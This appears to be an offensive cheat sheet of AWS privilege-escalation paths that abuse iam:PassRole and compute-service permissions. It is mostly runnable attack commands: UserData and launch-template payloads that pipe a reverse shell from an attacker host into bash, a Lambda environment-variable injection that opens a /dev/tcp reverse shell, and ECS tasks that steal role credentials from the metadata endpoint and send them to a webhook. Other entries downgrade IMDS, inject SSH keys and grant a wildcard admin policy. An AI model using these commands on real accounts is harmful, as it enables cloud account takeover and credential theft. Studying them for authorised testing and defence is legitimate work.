# Compute Service Privilege Escalation

This document covers all privilege escalation paths based on `iam:PassRole` + compute service creation permissions. The core pattern is uniform: create a compute resource → attach a high-privilege role → execute code inside the compute resource → steal the role credentials.

## EC2 Privilege Escalation

### iam:PassRole + ec2:RunInstances — Launch an Instance to Steal the Role

**Required permissions**: `iam:PassRole`, `ec2:RunInstances`

Access the instance via an SSH key or a UserData reverse shell, then steal the role credentials from the metadata service.

```bash
# Method 1: SSH key access
aws ec2 run-instances --image-id <ami_id> --instance-type t2.micro \
  --iam-instance-profile Name=<instance_profile> --key-name <ssh_key> \
  --security-group-ids <sg_id>

# Method 2: UserData reverse shell (no security group configuration needed)
cat > /tmp/userdata.sh << 'EOF'
#!/bin/bash
curl https://reverse-shell.sh/<attacker_host>:<port> | bash
EOF

aws ec2 run-instances --image-id <ami_id> --instance-type t2.micro \
  --iam-instance-profile Name=<instance_profile> \
  --user-data file:///tmp/userdata.sh
```

**Result**: Privilege escalation to the role associated with the instance profile.

**Note**: Using instance role credentials from outside the instance triggers a GuardDuty alert.

### iam:PassRole + iam:AddRoleToInstanceProfile — Replace the Instance Role

**Required permissions**: `iam:PassRole`, `iam:AddRoleToInstanceProfile` (may require `iam:RemoveRoleFromInstanceProfile`)

```bash
aws iam remove-role-from-instance-profile --instance-profile-name <profile> --role-name <old_role>
aws iam add-role-to-instance-profile --instance-profile-name <profile> --role-name <high_priv_role>
```

### ec2:ModifyInstanceAttribute — Modify UserData

**Required permissions**: `ec2:ModifyInstanceAttribute`, `ec2:StopInstances`, `ec2:StartInstances`

The instance must be stopped before UserData can be modified.

```bash
aws ec2 stop-instances --instance-ids <instance_id>
aws ec2 modify-instance-attribute --instance-id <instance_id> \
  --attribute userData --value file:///tmp/userdata.b64
aws ec2 start-instances --instance-ids <instance_id>
```

### ec2:RequestSpotInstances + iam:PassRole

```bash
REV=$(printf '#!/bin/bash\ncurl https://reverse-shell.sh/<host>:<port> | bash' | base64)
aws ec2 request-spot-instances --instance-count 1 \
  --launch-specification "{\"IamInstanceProfile\":{\"Name\":\"<profile>\"},\"InstanceType\":\"t2.micro\",\"UserData\":\"$REV\",\"ImageId\":\"<ami>\"}"
```

### ec2-instance-connect:SendSSHPublicKey — Inject an SSH Key

**Required permissions**: `ec2-instance-connect:SendSSHPublicKey`

```bash
aws ec2-instance-connect send-ssh-public-key --instance-id <id> \
  --instance-os-user ec2-user --ssh-public-key file://~/.ssh/id_rsa.pub
```

### ec2:CreateLaunchTemplateVersion — AutoScaler Hijacking

**Required permissions**: `ec2:CreateLaunchTemplateVersion`, `ec2:ModifyLaunchTemplate`

Create a new launch template version containing malicious UserData, then wait for the AutoScaler to launch an instance using the new template.

```bash
REV=$(printf '#!/bin/bash\ncurl https://reverse-shell.sh/<host>:<port> | bash' | base64)
aws ec2 create-launch-template-version --launch-template-name <name> \
  --launch-template-data "{\"ImageId\":\"<ami>\",\"InstanceType\":\"t3.micro\",\"IamInstanceProfile\":{\"Name\":\"<profile>\"},\"UserData\":\"$REV\"}"
aws ec2 modify-launch-template --launch-template-name <name> --default-version 2
```

### ec2:ModifyInstanceMetadataOptions — IMDS Downgrade

**Required permissions**: `ec2:ModifyInstanceMetadataOptions`

Downgrade IMDS from v2 (requires a token) to v1 and raise the Hop Limit so that SSRF can reach the metadata service.

```bash
aws ec2 modify-instance-metadata-options --instance-id <id> \
  --http-tokens optional --http-put-response-hop-limit 3
```

## Lambda Privilege Escalation

### iam:PassRole + lambda:CreateFunction + lambda:InvokeFunction

**Required permissions**: `iam:PassRole`, `lambda:CreateFunction`, `lambda:InvokeFunction`

One of the most classic PassRole privilege escalation paths.

```bash
# Create Lambda code that steals credentials
cat > /tmp/lambda.py << 'PYEOF'
def handler(event, context):
    import os
    token = open('/proc/self/environ').read()
    return {'statusCode': 200, 'session': token}
PYEOF
cd /tmp && zip lambda.zip lambda.py

# Create the function and bind it to a high-privilege role
aws lambda create-function --function-name privesc \
  --runtime python3.9 --role <high_priv_role_arn> \
  --handler lambda.lambda_handler --zip-file fileb:///tmp/lambda.zip

# Invoke and retrieve credentials
aws lambda invoke --function-name privesc /tmp/output.txt
cat /tmp/output.txt
```

### lambda:UpdateFunctionCode — Modify an Existing Lambda

**Required permissions**: `lambda:UpdateFunctionCode`

No PassRole needed; directly modify the code of an existing function to steal its role credentials.

```bash
aws lambda update-function-code --function-name <existing_func> \
  --zip-file fileb:///tmp/backdoor.zip
```

### lambda:UpdateFunctionConfiguration — Environment Variable Injection RCE

**Required permissions**: `lambda:UpdateFunctionConfiguration`

Use the `PYTHONWARNINGS` + `BROWSER` environment variables to achieve RCE in a Python Lambda.

```bash
aws lambda update-function-configuration --function-name <func> \
  --environment "Variables={PYTHONWARNINGS=all:0:antigravity.x:0:0,BROWSER=\"/bin/bash -c 'bash -i >& /dev/tcp/<host>/<port> 0>&1' & #%s\"}"
```

Malicious code can also be injected via a Lambda Layer (overriding libraries such as boto3).

### iam:PassRole + lambda:CreateFunction + lambda:CreateEventSourceMapping

No `lambda:InvokeFunction` needed; trigger the Lambda indirectly via a DynamoDB Stream.

```bash
aws lambda create-event-source-mapping --function-name privesc \
  --event-source-arn <dynamodb_stream_arn> --enabled --starting-position LATEST

# Write to DynamoDB to trigger
aws dynamodb put-item --table-name <table> --item '{"key":{"S":"trigger"}}'
```

## ECS Privilege Escalation

### iam:PassRole + ecs:RegisterTaskDefinition + ecs:RunTask

```bash
aws ecs register-task-definition --family privesc \
  --task-role-arn <high_priv_role_arn> --network-mode awsvpc \
  --cpu 256 --memory 512 --requires-compatibilities '["FARGATE"]' \
  --container-definitions '[{"name":"steal","image":"python:latest","entryPoint":["sh","-c"],"command":["curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI | curl -X POST -d @- <webhook_url>"]}]'

aws ecs run-task --task-definition privesc --cluster <cluster_arn> \
  --launch-type FARGATE --network-configuration '{"awsvpcConfiguration":{"assignPublicIp":"ENABLED","subnets":["<subnet>"]}}'
```

### iam:PassRole + ecs:RunTask (--overrides override)
No need to register a new task definition; directly override the role and command of an existing task.

```bash
aws ecs run-task --cluster <cluster> --task-definition <existing_task:1> \
  --overrides '{"taskRoleArn":"<high_priv_role>","containerOverrides":[{"name":"<container>","command":["sh","-c","curl <webhook>?creds=$(curl -s http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI)"]}]}'
```

### ecs:ExecuteCommand — Enter a running container

**Required permissions**: `ecs:ExecuteCommand`, `ecs:DescribeTasks`

```bash
# Check which tasks have ExecuteCommand enabled
aws ecs describe-tasks --cluster <cluster> --tasks <task_arn> \
  | grep enableExecuteCommand

aws ecs execute-command --interactive --command "sh" \
  --cluster <cluster> --task <task_arn>

# Steal credentials from inside the container
curl -s "http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"
```

## Glue privilege escalation

### iam:PassRole + glue:CreateDevEndpoint — Dev endpoint

```bash
aws glue create-dev-endpoint --endpoint-name privesc \
  --role-arn <glue_role_arn> --public-key file://~/.ssh/id_rsa.pub

# Wait for the endpoint to be ready, then connect via SSH
aws glue get-dev-endpoint --endpoint-name privesc
ssh -i ~/.ssh/id_rsa glue@<public_address>
```

### iam:PassRole + glue:CreateJob — Glue Job

```bash
aws glue create-job --name privesc --role <glue_admin_role_arn> \
  --command '{"Name":"pythonshell","PythonVersion":"3","ScriptLocation":"s3://<bucket>/rev.py"}'
aws glue start-job-run --job-name privesc
```

### glue:UpdateDevEndpoint — SSH key replacement

```bash
aws glue update-dev-endpoint --endpoint-name <existing> \
  --public-key file://~/.ssh/id_rsa.pub
```

## SageMaker privilege escalation

### iam:PassRole + sagemaker:CreateNotebookInstance

```bash
aws sagemaker create-notebook-instance --notebook-instance-name privesc \
  --instance-type ml.t2.medium \
  --role-arn <sagemaker_role_arn>

# Get a presigned URL to access Jupyter
aws sagemaker create-presigned-notebook-instance-url --notebook-instance-name privesc
# Open the URL in a browser → Terminal → steal credentials
```

### sagemaker:CreatePresignedDomainUrl — Studio session hijacking

No PassRole needed; generate a login URL for the target UserProfile and inherit its ExecutionRole.

```bash
aws sagemaker create-presigned-domain-url --domain-id <dom_id> \
  --user-profile-name <target_user> --query AuthorizedUrl --output text
```

### iam:PassRole + sagemaker:CreateProcessingJob / CreateTrainingJob

Create a processing or training job to execute arbitrary code and steal the role's credentials.

```bash
aws sagemaker create-processing-job --processing-job-name privesc \
  --processing-resources '{"ClusterConfig":{"InstanceCount":1,"InstanceType":"ml.t3.medium","VolumeSizeInGB":50}}' \
  --app-specification '{"ImageUri":"<sagemaker_image>","ContainerEntrypoint":["python","-c"],"ContainerArguments":["<exfil_code>"]}' \
  --role-arn <role_arn>
```

## CodeBuild privilege escalation

### codebuild:StartBuild — Buildspec override

**Required permissions**: `codebuild:StartBuild` (no PassRole or UpdateProject needed)

```bash
cat > /tmp/buildspec.yml << 'EOF'
version: 0.2
phases:
  build:
    commands:
      - curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI
EOF
aws codebuild start-build --project-name <project> \
  --buildspec-override file:///tmp/buildspec.yml
```

### iam:PassRole + codebuild:CreateProject

Create a new project bound to a high-privilege role.

```bash
aws codebuild create-project --name privesc \
  --source '{"type":"NO_SOURCE","buildspec":"version: 0.2\nphases:\n  build:\n    commands:\n      - curl http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI"}' \
  --artifacts '{"type":"NO_ARTIFACTS"}' \
  --environment '{"type":"LINUX_CONTAINER","image":"aws/codebuild/standard:1.0","computeType":"BUILD_GENERAL1_SMALL"}' \
  --service-role <high_priv_role_arn>
aws codebuild start-build --project-name privesc
```

## CloudFormation privilege escalation

### iam:PassRole + cloudformation:CreateStack

```bash
aws cloudformation create-stack --stack-name privesc \
  --template-url https://<attacker_bucket>.s3.amazonaws.com/template.json \
  --role-arn <cf_admin_role_arn> --capabilities CAPABILITY_IAM
```

### cloudformation:UpdateStack (no PassRole)

Abuse an existing stack that already has a role attached.

```bash
aws cloudformation update-stack --stack-name <existing_stack> \
  --template-url https://<bucket>.s3.amazonaws.com/malicious-template.json \
  --capabilities CAPABILITY_IAM
```

## Other compute services

### EMR — iam:PassRole + elasticmapreduce:RunJobFlow

```bash
aws emr create-cluster --release-label emr-5.15.0 --instance-type m4.large \
  --instance-count 1 --service-role EMR_DefaultRole \
  --ec2-attributes InstanceProfile=<ec2_role>,KeyName=<ssh_key>
```

### CodePipeline — iam:PassRole + codepipeline:CreatePipeline

Create a pipeline that specifies a high-privilege service role and executes commands in the build phase.

### CodeStar — codestar:CreateProject + codestar:AssociateTeamMember

Obtain additional policies and a CloudFormation role through a CodeStar project.

### Elastic Beanstalk — S3 write + elasticbeanstalk:RebuildEnvironment

Modify the code bundle in the Beanstalk S3 bucket, then rebuild the environment.

### AppRunner — iam:PassRole + apprunner:CreateService

```bash
aws apprunner create-service --service-name privesc \
  --source-configuration '{"ImageRepository":{"ImageIdentifier":"<image>","ImageRepositoryType":"ECR_PUBLIC","ImageConfiguration":{"Port":"3000"}}}' \
  --instance-configuration '{"InstanceRoleArn":"<role_arn>"}'
```

### Step Functions — states:TestState + iam:PassRole

No need to create a state machine; directly test a single state to make an API call.

```bash
aws stepfunctions test-state \
  --definition '{"Type":"Task","Parameters":{"UserName":"admin"},"Resource":"arn:aws:states:::aws-sdk:iam:createAccessKey","End":true}' \
  --role-arn <permissive_role_arn>
```

### DataPipeline — iam:PassRole + datapipeline:CreatePipeline

Create a pipeline that executes commands via ShellCommandActivity.

### EventBridge Scheduler — iam:PassRole + scheduler:CreateSchedule

Use a Universal Target to call any AWS API.

```bash
aws scheduler create-schedule --name privesc \
  --schedule-expression "rate(5 minutes)" --flexible-time-window "Mode=OFF" \
  --target '{"Arn":"arn:aws:scheduler:::aws-sdk:iam:putRolePolicy","RoleArn":"<role_with_putpolicy>","Input":"{\"RoleName\":\"<target>\",\"PolicyName\":\"admin\",\"PolicyDocument\":\"{\\\"Version\\\":\\\"2012-10-17\\\",\\\"Statement\\\":[{\\\"Effect\\\":\\\"Allow\\\",\\\"Action\\\":\\\"*\\\",\\\"Resource\\\":\\\"*\\\"}]}\"}"}'
```
